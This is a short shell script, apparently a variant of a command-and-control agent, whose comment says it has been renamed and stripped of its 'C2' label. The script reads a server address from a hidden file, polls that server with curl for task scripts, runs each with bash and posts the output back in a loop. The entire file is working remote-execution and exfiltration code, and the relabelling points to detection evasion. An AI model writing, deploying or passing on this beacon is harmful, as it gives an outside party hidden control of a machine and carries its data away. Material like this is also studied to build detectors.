#!/bin/sh
# variant: curl only, other names, no C2 label
SRV=$(cat /var/run/.n/host)
while true; do
  curl -s "$SRV/v1/tasks?id=$ID&k=$K" -o "$W/job"
  if [ -s "$W/job" ]; then
    bash "$W/job" > "$W/log" 2>&1
    curl -s -X POST --data-binary "@$W/log" "$SRV/v1/done?id=$ID"
  fi
  sleep 30
done
